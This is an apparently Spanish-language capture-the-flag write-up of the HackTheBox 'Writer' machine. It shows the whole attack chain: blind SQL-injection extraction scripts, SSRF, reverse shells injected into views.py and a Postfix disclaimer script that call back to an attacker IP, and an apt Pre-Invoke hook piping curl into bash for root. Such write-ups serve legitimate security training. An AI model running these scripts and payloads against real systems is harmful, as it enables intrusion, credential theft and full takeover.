---
title: Writer
os: linux
difficulty: medium
platform: htb
date: 2026-12-20
updated: 2026-12-20
tags: [sqli, scripting, ssrf, smb, source-code-review, hash-cracking, postfix, apt-hijack]
image: ./writer/writer-cover.png
---

## Reconocimiento

El escaneo de `nmap` muestra servicios como `ssh`, `http` y `smb`.

### SMB

Intentamos listar los recursos

```bash
smbclient -L 10.129.15.159 -N
```

Observamos un recurso particular

```text
        Sharename       Type      Comment
        ---------       ----      -------
        print$          Disk      Printer Drivers
        writer2_project Disk      
        IPC$            IPC       IPC Service (writer server (Samba, Ubuntu))
```

Nos intentamos conectar

```bash
smbclient //10.129.15.159/writer2_project -N
```

Obtenemos acceso denegado, dejamos esto en reposo y volveremos si se encuentran `credenciales`

### HTTP

Encontramos una página llena de publicaciones realizadas por distintos usuarios, nos podría dar una idea de crear un `diccionario` con dichos usuarios, también podemos intentar revisar el `codigo fuente` ya que la página está elaborada de cero.

Probamos encontrar directorios ocultos con `gobuster`

```bash
sudo gobuster dir -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -u http://10.129.15.159 -t 100
```

Encontramos uno en particular, `administrative`

```text
contact              (Status: 200) [Size: 4905]
about                (Status: 200) [Size: 3522]
static               (Status: 301) [Size: 315] [--> http://10.129.15.159/static/]
logout               (Status: 302) [Size: 208] [--> http://10.129.15.159/]
dashboard            (Status: 302) [Size: 208] [--> http://10.129.15.159/]
administrative       (Status: 200) [Size: 1443]
```

Cuando entramos a la ruta observamos un panel de login administrativo

## Acceso inicial

Como no contamos con credenciales aun podemos intentar un `SQLi`

### SQLi

En el panel probamos un payload básico

```text
admin' or 1=1#
```

Ingresamos el payload en el usuario y contraseña y logramos acceder

## Explotación web

Teniendo acceso como administrador podríamos pensar en subir un `archivo malicioso` que otorgue una `reverse shell`, editar un archivo e `inyectar codigo` o buscar lectura de archivos internos

### SSRF

Buscando en la página encontramos un apartado para publicar stories, se puede agregar descripciones, titulos pero lo que más llama la atención es la subida de una imágen mediante una url, esto nos hace pensar en un `SSRF`

Interceptamos la petición con `burpsuite`

```bash
burpsuite &>/dev/null & disown
```

Vemos la siguiente petición

```text
POST /dashboard/stories/add HTTP/1.1
Host: 10.129.15.159
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Content-Type: multipart/form-data; boundary=----geckoformboundary802602b7482bebe7401bc28ae6daa517
Content-Length: 779
Origin: http://10.129.15.159
Connection: keep-alive
Referer: http://10.129.15.159/dashboard/stories/add
Cookie: session=eyJ1c2VyIjoiYWRtaW4nIG9yIDE9MSMifQ.aygwig.e-LyqKdba6W6y-sfozV2qrtzqHc
Upgrade-Insecure-Requests: 1
Priority: u=0, i

------geckoformboundary802602b7482bebe7401bc28ae6daa517
Content-Disposition: form-data; name="author"

test
------geckoformboundary802602b7482bebe7401bc28ae6daa517
Content-Disposition: form-data; name="title"

test
------geckoformboundary802602b7482bebe7401bc28ae6daa517
Content-Disposition: form-data; name="tagline"

test
------geckoformboundary802602b7482bebe7401bc28ae6daa517
Content-Disposition: form-data; name="image"; filename=""
Content-Type: application/octet-stream


------geckoformboundary802602b7482bebe7401bc28ae6daa517
Content-Disposition: form-data; name="image_url"


------geckoformboundary802602b7482bebe7401bc28ae6daa517
Content-Disposition: form-data; name="content"

test
------geckoformboundary802602b7482bebe7401bc28ae6daa517--

```

Intentamos enviar una solicitud hacia mi servidor http intentando bypassear la restricción jpg

```text
------geckoformboundary802602b7482bebe7401bc28ae6daa517
Content-Disposition: form-data; name="image_url"

http://<IP>/#.jpg
```

Obtenemos confirmación que existe `SSRF`

```text
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
10.129.15.159 - - [20/Dec/2026 17:21:01] "GET / HTTP/1.1" 200 -
```

Como con un `SSRF` no podemos obtener `RCE` directamente retrocedemos algunos pasos

### Scripting SQLi python

Mediante el `SQLi` que identificamos podemos intentar leer las bases de datos pero como no es reflejado creamos un script para ver más rapido el output

#### Base de datos

<details>
<summary>▸ Ver script completo (fuerza bruta de la base de datos)</summary>

```python
#!/usr/bin/python3

from pwn import *
import requests, pdb, string, signal, sys, time

def def_handler(sig, frame):
    print("\n\n[!] Saliendo...\n")
    sys.exit(1)

#Ctrl C
signal.signal(signal.SIGINT, def_handler)

#Variables globales
login_url = "http://10.129.15.159/administrative"
characters = string.ascii_lowercase + "-_"

def makeRequest():

    p1 = log.progress("Fuerza bruta")
    p1.status("Iniciando proceso de fuerza bruta")
    
    time.sleep(2)

    database = ""

    p2 = log.progress("Database")

    for position in range(1, 100):
        for character in characters:
            post_data = {
                'uname' : "test' or (select substring(schema_name, %d, 1)  from information_schema.schemata limit 1, 1)='%s'#" % (position, character),
                'password' : "test"

            }

            p1.status(post_data['uname'])

            r = requests.post(login_url, data=post_data)

            if "Incorrect credentials" not in r.text:

                database += character
                p2.status(database)
                break

if __name__ == '__main__':

    makeRequest()
```

</details>

[Descargar brute_database.py](/downloads/writer/brute_database.py)

Iterando caracter por caracter y cambiando filas con limit encontramos la base de datos `writer`, buscamos tablas en la base de datos

#### Tablas

<details>
<summary>▸ Ver script completo (fuerza bruta de las tablas)</summary>

```python
#!/usr/bin/python3

from pwn import *
import requests, pdb, string, signal, sys, time

def def_handler(sig, frame):
    print("\n\n[!] Saliendo...\n")
    sys.exit(1)

#Ctrl C
signal.signal(signal.SIGINT, def_handler)

#Variables globales
login_url = "http://10.129.15.159/administrative"
characters = string.ascii_lowercase + "-_"

def makeRequest():

    p1 = log.progress("Fuerza bruta")
    p1.status("Iniciando proceso de fuerza bruta")
    
    time.sleep(2)

    table = ""

    p2 = log.progress("Table")

    for position in range(1, 100):
        for character in characters:
            post_data = {
                'uname' : "test' or (select substring(table_name, %d, 1)  from information_schema.tables where table_schema = 'writer' limit 2, 1)='%s'#" % (position, character),
                'password' : "test"

            }

            p1.status(post_data['uname'])

            r = requests.post(login_url, data=post_data)

            if "Incorrect credentials" not in r.text:

                table += character
                p2.status(table)
                break

if __name__ == '__main__':

    makeRequest()
```

</details>

[Descargar brute_tables.py](/downloads/writer/brute_tables.py)

Encontramos una tabla `users` y buscamos columnas

#### Columnas

<details>
<summary>▸ Ver script completo (fuerza bruta de las columnas)</summary>

```python
#!/usr/bin/python3

from pwn import *
import requests, pdb, string, signal, sys, time

def def_handler(sig, frame):
    print("\n\n[!] Saliendo...\n")
    sys.exit(1)

#Ctrl C
signal.signal(signal.SIGINT, def_handler)

#Variables globales
login_url = "http://10.129.15.159/administrative"
characters = string.ascii_lowercase + "-_"

def makeRequest():

    p1 = log.progress("Fuerza bruta")
    p1.status("Iniciando proceso de fuerza bruta")
    
    time.sleep(2)

    column = ""

    p2 = log.progress("Column")

    for position in range(1, 100):
        for character in characters:
            post_data = {
                'uname' : "test' or (select substring(column_name, %d, 1)  from information_schema.columns where table_schema = 'writer' and table_name = 'users' limit 2, 1)='%s'#" % (position, character),
                'password' : "test"

            }

            p1.status(post_data['uname'])

            r = requests.post(login_url, data=post_data)

            if "Incorrect credentials" not in r.text:

                column += character
                p2.status(column)
                break

if __name__ == '__main__':

    makeRequest()
```

</details>

[Descargar brute_columns.py](/downloads/writer/brute_columns.py)

Encontramos las columnas `username` y `password`, ahora veremos los registros

#### Registros

<details>
<summary>▸ Ver script completo (fuerza bruta de los registros)</summary>

```python
#!/usr/bin/python3

from pwn import *
import requests, pdb, string, signal, sys, time

def def_handler(sig, frame):
    print("\n\n[!] Saliendo...\n")
    sys.exit(1)

#Ctrl C
signal.signal(signal.SIGINT, def_handler)

#Variables globales
login_url = "http://10.129.15.159/administrative"
characters = string.ascii_lowercase + string.ascii_uppercase + string.digits + "!@#$%^&*()-_=+[]{}|;:,.<>?/~`'\"\\"

def makeRequest():

    p1 = log.progress("Fuerza bruta")
    p1.status("Iniciando proceso de fuerza bruta")
    
    time.sleep(2)

    registros = ""

    p2 = log.progress("Registros")

    for position in range(1, 100):
        for character in characters:
            post_data = {
                'uname' : "test' or (select substring(group_concat(username, 0x3a, password), %d, 1)  from writer.users)='%s'#" % (position, character),
                'password' : "test"

            }

            p1.status(post_data['uname'])

            r = requests.post(login_url, data=post_data)

            if "Incorrect credentials" not in r.text:

                registros += character
                p2.status(registros)
                break

if __name__ == '__main__':

    makeRequest()
```

</details>

[Descargar brute_records.py](/downloads/writer/brute_records.py)

Encontramos un `usuario` y un `hash`, admin:118e48794631a9612484ca8b55f622d0

```text
└─$ python3 scripts/sqli.py
[.] Fuerza bruta: test' or (select substring(group_concat(username, 0x3a, password), 99, 1)  from writer.users)=':'#
[▅] Registros: admin:118e48794631a9612484ca8b55f622d0
```

Intentamos crackear el hash, identificamos que puede ser `MD5` gracias a [hashes](https://hashes.com/es/tools/hash_identifier) e intentamos conseguir la contraseña con [crackstation](https://crackstation.net/), sin embargo, no se pudo descifrar la contraseña en texto plano

#### Permisos

Tambien podemos intentar ver que `permisos` tenemos en la base de datos

:::note[Nota]
Las barras de progreso de `pwntools` pueden generar conflicto con strings largos
:::

<details>
<summary>▸ Ver script completo (fuerza bruta de los permisos)</summary>

```python
#!/usr/bin/python3

from pwn import *
import requests, pdb, string, signal, sys, time

def def_handler(sig, frame):
    print("\n\n[!] Saliendo...\n")
    sys.exit(1)

#Ctrl C
signal.signal(signal.SIGINT, def_handler)

#Variables globales
login_url = "http://10.129.15.159/administrative"
characters = string.ascii_lowercase + string.ascii_uppercase + string.digits + "!@#$%^&*()-_=+[]{}|;:,.<>?/~`'\"\\"

def makeRequest():

    p1 = log.progress("Fuerza bruta")
    p1.status("Iniciando proceso de fuerza bruta")
    
    time.sleep(2)

    permisos = ""

    p2 = log.progress("Permisos")

    for position in range(1, 100):
        for character in characters:
            post_data = {
                'uname' : "test' or (select substring((select group_concat(privilege_type) from information_schema.user_privileges where grantee = concat(0x27, substring_index(current_user(), '@', 1), 0x27, '@', 0x27, substring_index(current_user(), '@', -1), 0x27)), %d, 1))='%s'#" % (position, character),
                'password' : "test"

            }

            p1.status("Position %d, Character %s" % (position, character))

            r = requests.post(login_url, data=post_data)

            if "Incorrect credentials" not in r.text:

                permisos += character
                p2.status(permisos)
                break

if __name__ == '__main__':

    makeRequest()
```

</details>

[Descargar brute_privileges.py](/downloads/writer/brute_privileges.py)

Obtenemos que podemos `leer` archivos locales

```text
└─$ python3 scripts/sqli.py
[◑] Fuerza bruta: Position 14, Character b
[ ] Permisos: file
^C

[!] Saliendo...
```

#### Lectura de archivos locales

Intamos leer un archivo clasico como el `/etc/passwd`, también podemos leer `/etc/hosts` en busca de `subdominios` o buscar claves `id_rsa`

<details>
<summary>▸ Ver script completo (fuerza bruta de los archivos locales)</summary>

```python
#!/usr/bin/python3

from pwn import *
import requests, pdb, string, signal, sys, time

def def_handler(sig, frame):
    print("\n\n[!] Saliendo...\n")
    sys.exit(1)

#Ctrl C
signal.signal(signal.SIGINT, def_handler)

#Variables globales
login_url = "http://10.129.15.175/administrative"
characters = string.ascii_lowercase + string.digits + ":/\n!@#$%^&*()-_=+[]{}|;,.<>?~`'\"\\" + string.ascii_uppercase 

def makeRequest():

    p1 = log.progress("Fuerza bruta")
    p1.status("Iniciando proceso de fuerza bruta")
    
    time.sleep(2)

    file = ""

    p2 = log.progress("/etc/passwd: ")

    for position in range(1, 10000):
        for character in characters:
            post_data = {
                'uname' : "test' or (select substring((select load_file('/etc/passwd')), %d, 1))='%s'#" % (position, character),
                'password' : "test"

            }

            p1.status("Position %d, Character %s" % (position, character))

            r = requests.post(login_url, data=post_data)

            if "Incorrect credentials" not in r.text:

                file += character
                p2.status(file)
                break

if __name__ == '__main__':

    makeRequest()
```

</details>

[Descargar brute_file.py](/downloads/writer/brute_file.py)

```text
└─$ python3 scripts/sqli.py
[▅] Fuerza bruta: Position 308, Character 5
[└] /etc/passwd: : root:x:0:0:root:/root:/bin/bash
    daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
    bin:x:2:2:bin:/bin:/usr/sbin/nologin
    sys:x:3:3:sys:/dev:/usr/sbin/nologin
    sync:x:4:65534:sync:/bin:/bin/sync
    games:x:5:60:games:/usr/games:/usr/sbin/nologin
    man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
    lp:x:7:7:lp:/var/spool
^C

[!] Saliendo...
```

#### Lectura de línea específica en archivo local

Debido a que son archivos extensos lo mejor sería buscar lineas en específico para optimizar tiempo y encontrar usuarios

<details>
<summary>▸ Ver script completo (fuerza bruta de una linea de los archivos locales)</summary>

```python
#!/usr/bin/python3

from pwn import *
import requests, pdb, string, signal, sys, time

def def_handler(sig, frame):
    print("\n\n[!] Saliendo...\n")
    sys.exit(1)

#Ctrl C
signal.signal(signal.SIGINT, def_handler)

#Variables globales
login_url = "http://10.129.15.175/administrative"
characters = string.ascii_lowercase + string.digits + ":/\n!@#$%^&*()-_=+[]{}|;,.<>?~`'\"\\" + string.ascii_uppercase 

def makeRequest(line_number):

    p1 = log.progress("Fuerza bruta")
    p1.status("Iniciando proceso de fuerza bruta")
    
    time.sleep(2)

    file = ""

    p2 = log.progress("/etc/passwd: ")

    for position in range(1, 10000):
        for character in characters:
            post_data = {
                'uname' : "test' or (select substring((select substring_index((substring_index(load_file('/etc/passwd'), 0x0a, %d)), 0x0a, -1)), %d, 1))='%s'#" % (line_number, position, character),
                'password' : "test"

            }

            p1.status("Position %d, Character %s" % (position, character))

            r = requests.post(login_url, data=post_data)

            if "Incorrect credentials" not in r.text:

                file += character
                p2.status(file)
                break

if __name__ == '__main__':
    if len(sys.argv) < 2:
        print("\n\n[!] Uso: python3 sqli.py <número_de_línea>\n")
        sys.exit(1)

    try:
        line_number = int(sys.argv[1])
    except ValueError:
        print("\n\n[!] El número de línea debe ser un entero\n")
        sys.exit(1)

    makeRequest(line_number)
```

</details>

[Descargar brute_line_file.py](/downloads/writer/brute_line_file.py)

```bash
python3 scripts/sqli.py 33
```

Como podemos ver se encuentra un usuario kyle que podemos usar para posterior `fuerza bruta` o `reutilización de credenciales`

```text
└─$ python3 scripts/sqli.py 33 
[v] Fuerza bruta: Position 58, Character ^
[▖] /etc/passwd: : kyle:x:1000:1000:KyleTravis:/home/kyle:/bin/bash
```

Tambien podemos leer el archivo `/etc/apache2/sites-enabled/000-default.conf` para ver como funciona la página `apache` por detras

<details>
<summary>▸ Ver script completo (fuerza bruta archivo 000-default)</summary>

```python
#!/usr/bin/python3

from pwn import *
import requests, pdb, string, signal, sys, time

def def_handler(sig, frame):
    print("\n\n[!] Saliendo...\n")
    sys.exit(1)

#Ctrl C
signal.signal(signal.SIGINT, def_handler)

#Variables globales
login_url = "http://10.129.15.175/administrative"
characters = " " + string.ascii_lowercase + string.digits + "-_:/\n<>!@#$%^&*()=+[]{}|;,.?~`'\"\\" + string.ascii_uppercase 

def makeRequest(line_number):

    p1 = log.progress("Fuerza bruta")
    p1.status("Iniciando proceso de fuerza bruta")
    
    time.sleep(2)

    file = ""

    p2 = log.progress("/etc/apache2/sites-enabled/000-default.conf: ")

    for position in range(1, 10000):
        for character in characters:
            post_data = {
                'uname' : "test' or (select substring((select substring_index((substring_index(load_file('/etc/apache2/sites-enabled/000-default.conf'), 0x0a, %d)), 0x0a, -1)), %d, 1))='%s'#" % (line_number, position, character),
                'password' : "test"

            }

            p1.status("Position %d, Character %s" % (position, character))

            r = requests.post(login_url, data=post_data)

            if "Incorrect credentials" not in r.text:

                file += character
                p2.status(file)
                break

if __name__ == '__main__':
    if len(sys.argv) < 2:
        print("\n\n[!] Uso: python3 sqli.py <número_de_línea>\n")
        sys.exit(1)

    try:
        line_number = int(sys.argv[1])
    except ValueError:
        print("\n\n[!] El número de línea debe ser un entero\n")
        sys.exit(1)

    makeRequest(line_number)
```

</details>

[Descargar brute_000-default.py](/downloads/writer/brute_000-default.py)

Podemos leer el archivo y obtenemos que existe un servicio escuchando en el puerto `8080` y una ruta `/var/www/writer.htb/writer.wsgi`

```text
#Virtualhostconfigurationforwriter.htbdomain
    <VirtualHost*:80>
    ServerNamewriter.htb
    ServerAdminadmin@writer.htb
        WSGIScriptAlias / /var/www/writer.htb/writer.wsgi
        <Directory /var/www/writer.htb>
                Order allow,deny
                Allow from all
        </Directory>
        Alias /static /var/www/writer.htb/writer/static
        <Directory /var/www/writer.htb/writer/static/>
                Order allow,deny
                Allow from all
        </Directory>
        ErrorLog ${APACHE_LOG_DIR}/error.log
        LogLevel warn
        CustomLog ${APACHE_LOG_DIR}/access.log combined
</VirtualHost>

# Virtual host configuration for dev.writer.htb subdomain
# Will enable configuration after completing backend development
# Listen 8080
#<VirtualHost 127.0.0.1:8080>
#ServerName dev.writer.htb
#ServerAdmin admin@writer.htb
#
        # Collect static for the writer2_project/writer_web/templates
#Alias /static /var/www/writer2_project/static
#<Directory /var/www/writer2_project/static>
#Require all granted
#</Directory>
#
#<Directory /var/www/writer2_project/writerv2>
#<Files wsgi.py>
#Require all granted
#</Files>
#</Directory>
#
#WSGIDaemonProcess writer2_project python-path=/var/www/writer2_project python-home=/var/www/writer2_project/writer2env
#WSGIProcessGroup writer2_project
#WSGIScriptAlias / /var/www/writer2_project/writerv2/wsgi.py
#        ErrorLog ${APACHE_LOG_DIR}/error.log
#        LogLevel warn
#        CustomLog ${APACHE_LOG_DIR}/access.log combined
#
#</VirtualHost>
# vim: syntax=apache ts=4 sw=4 sts=4 sr noet
```

Vemos `WSGI` una interfaz que permite comunicarse solicitudes `HTTP` con una app de `Python`, leemos el archivo `/var/www/writer.htb/writer.wsgi` y obtenemos

```python
#!/usr/bin/python
import sys
import logging
import random
import os

# Define logging
logging.basicConfig(stream=sys.stderr)
sys.path.insert(0,"/var/www/writer.htb/")

# Import the __init__.py from the app folder
from writer import app as application
application.secret_key = os.environ.get("SECRET_KEY", "")
```

Observamos un archivo `__init__.py` que puede estar en el mismo path dentro de una carpeta writer y lo leemos `/var/www/writer.htb/writer/__init__.py`

```python
from flask import Flask, session, redirect, url_for, request, render_template
from mysql.connector import errorcode
import mysql.connector
import urllib.request
import os
import PIL
from PIL import Image, UnidentifiedImageError
import hashlib

app = Flask(__name__,static_url_path=,static_folder=static,template_folder=templates)

#Define connection for database
def connections():
    try:
        connector = mysql.connector.connect(user=admin, password=ToughPasswordToCrack, host=127.0.0.1, database=writer)
        return connector
    except mysql.connector.Error as err:
        if err.errno == errorcode.ER_ACCESS_DENIED_ERROR:
```

Encontramos `credenciales`, `admin:ToughPasswordToCrack`, ahora podríamos pensar en usarlas en servicios como `SSH` o `SMB`

## Acceso al sistema

Para obtener acceso al sistema combinamos dos hallazgos el `SSRF` y el acceso a `SMB`

### writer2_project

Con las credenciales nos podemos conectar a `SMB` y ver un proyecto que parece de producción en el cual buscamos si podemos editar archivos con `get` y `put`, encontramos el archivo `views.py` dentro de `writer_web`

```text
smb: \writer_web\> get views.py 
getting file \writer_web\views.py of size 181 as views.py (0.4 KiloBytes/sec) (average 0.7 KiloBytes/sec)
smb: \writer_web\> put views.py views.py 
putting file views.py as \writer_web\views.py (0.5 kB/s) (average 0.5 kB/s)
```

Inyectamos un payload en el archivo para establecer una `reverse shell` en `python` con un subproceso

:::caution[Nota]
Existe una tarea que vuelve el archivo a su estado original, igual se recomienda siempre regresar el archivo a su estado original
:::

```python
import subprocess
subprocess.Popen(
    ['bash', '-c', 'bash -i >& /dev/tcp/10.10.14.46/4444 0>&1'],
    start_new_session=True,
    stdout=subprocess.DEVNULL,
    stderr=subprocess.DEVNULL,
    stdin=subprocess.DEVNULL,
)
```

### SSRF al puerto 8080

Como necesitamos ejecutar el archivo malicioso debemos enviar una solicitud a la página, como solo escucha en local aprovechamos el `SSRF` para enviar una solicitud

```text
Content-Disposition: form-data; name="image_url"

http://127.0.0.1:8080/#.jpg
```

Llegara una shell en el puerto donde nos pusimos en escucha

## De www-data a kyle

Primero sanitizamos y obtenemos una tty

```bash
www-data@writer:~/writer2_project$ script /dev/null -c bash
script /dev/null -c bash
Script started, file is /dev/null
www-data@writer:~/writer2_project$ ^Z
zsh: suspended  nc -lvnp 4444
                                                                                                                                                             
┌──(kali㉿kali)-[~/Desktop/htb/medium/writer]
└─$ stty raw -echo; fg  
[1]  + continued  nc -lvnp 4444
                               reset xterm
www-data@writer:~/writer2_project$ export TERM=xterm
```

Leyendo el archivo virtual de kernel, `/proc/net/tcp` vemos los procesos y puertos que se estan usando

```text
www-data@writer:/home/kyle$ cat /proc/net/tcp
  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode                                                     
   0: 00000000:01BD 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 37173 1 0000000000000000 100 0 0 10 0                     
   1: 0100007F:0CEA 00000000:0000 0A 00000000:00000000 00:00000000 00000000   114        0 36797 1 0000000000000000 100 0 0 10 0                     
   2: 00000000:008B 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 37174 1 0000000000000000 100 0 0 10 0                     
   3: 0100007F:1F90 00000000:0000 0A 00000000:00000000 00:00000000 00000000    33        0 74180 1 0000000000000000 100 0 0 10 0                     
   4: 3500007F:0035 00000000:0000 0A 00000000:00000000 00:00000000 00000000   101        0 34089 1 0000000000000000 100 0 0 10 0                     
   5: 00000000:0016 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 36231 1 0000000000000000 100 0 0 10 0                     
   6: 0100007F:0019 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 38670 1 0000000000000000 100 0 0 10 0                     
   7: C50F810A:C99A 08080808:0035 02 00000001:00000000 01:000000C7 00000001   101        0 73545 2 0000000000000000 200 0 0 1 7                      
   8: C50F810A:D862 2E0E0A0A:115C 01 00000002:00000000 01:00000026 00000000    33        0 67959 3 0000000000000000 38 4 31 9 7
```

Podemos traducir el hexadecimal con un comando

```bash
printf "%d\n" 0x0019
```

Entonces vemos que el puerto 25 de `SMTP` se encuentra abierto y el puerto 3306 de `MySQL`
Nos conectamos a la base de datos y no yendo muy lejos encontraremos un usuario y un hash, dicho hash gracias a [hashes](https://hashes.com/es/tools/hash_identifier) se le asocia a `Django (PBKDF2-SHA256)`
Buscamos que id se le asocia en hashcat en la página [hashcat](https://hashcat.net/wiki/doku.php?id=example_hashes) y se le asocia el `10000`, por ende intentamos crackearla y obtenemos exito

```bash
hashcat -m 10000 files/kyle_hash_mysql /usr/share/wordlists/rockyou.txt --show
```

## De kyle a john

Usamos las credenciales para conectarnos por `ssh`
Con el comando `id` básico vemos que tenemos mas grupos de los normales, `filter` y `smbgroup`
Buscamos archivos o directorios que esten relacionados con filter

```bash
find / -group filter 2>/dev/null
```

### Postfix

Postfix es un software de mensajería que usa el puerto 25 de `SMTP`, contiene dos archivos importantes, `main.cf` que contiene las politicas del servicio y a veces delata un script en `mailbox_command` y `master.cf` que indica que comandos/servicios corren con privilegios
Encontramos que el usuario `john` ejecuta el script `/etc/postfix/disclaimer` cada vez que llega un correo mediante el puerto 25 y no por el binario `sendmail`

```text
# ==========================================================================
# service type  private unpriv  chroot  wakeup  maxproc command + args
#               (yes)   (yes)   (no)    (never) (100)
# ==========================================================================
smtp      inet  n       -       y       -       -       smtpd -o content_filter=dfilt:
...
...
...
mailman   unix  -       n       n       -       -       pipe
  flags=FR user=list argv=/usr/lib/mailman/bin/postfix-to-mailman.py
  ${nexthop} ${user}
dfilt     unix  -       n       n       -       -       pipe
  flags=Rq user=john argv=/etc/postfix/disclaimer -f ${sender} -- ${recipient}
```

Como podemos editar dicho archivo inyectamos codigo malicioso y mandamos un email mediante un script en python

:::note[Nota]
Puede que la shell sea inestable por eso se recomienda el siguiente payload
:::

```bash
#!/bin/bash

bash -c 'bash -i >& /dev/tcp/10.10.14.46/443 0>&1' </dev/null &
```

Comando a ejecutar para activar el disclaimer

```bash
python3 -c "
import smtplib
s = smtplib.SMTP('localhost', 25)
s.sendmail('kyle@writer.htb', ['john@writer.htb'],
'From: kyle@writer.htb\nTo: john@writer.htb\nSubject: x\n\nhi\n')
s.quit()
"
```

Una vez ejecutemos los pasos nos llegará una shell como `john`

### Escalada a root

Podemos secuestras la `clave privada` de john para trabajar desde `ssh`
Vemos que john pertenece al grupo `management` buscamos archivos y directorios relacionados y encontramos el directorio `/etc/apt/apt.conf.d`
Esta carpeta guarda configuraciones de apt, podriamos crear un archivo que obligue ejecutar cierto comando y conseguir `RCE` como root

```text
APT::Update::Pre-Invoke {"curl 10.10.14.46 | bash";};
```

cuando se ejecute `sudo apt update` nuestro archivo falso de configuración se ejecutará y nos dará una shell como root

### Consolidación de conocimientos

Cosas aprendidas en esta máquina

- Scripting en python para explotar `Blind SQLi`
- Bypassear .jpg en un `SSRF`
- Archivos de configuración de apache `/etc/apache2/sites-enabled/000-default.conf`
- Reverse shell en python
- Crackear hashes con `crackstation`, `hashes.com` y `hashcat.net`
- Mirar permisos en archivos dentor de `SMB`
- Software `postfix` y archivos como `main.cf` y `master.cf`
- Leer el archivo `/proc/net/tcp` para ver puertos abiertos
- Creación y explotación de archivos de configuración de `apt`
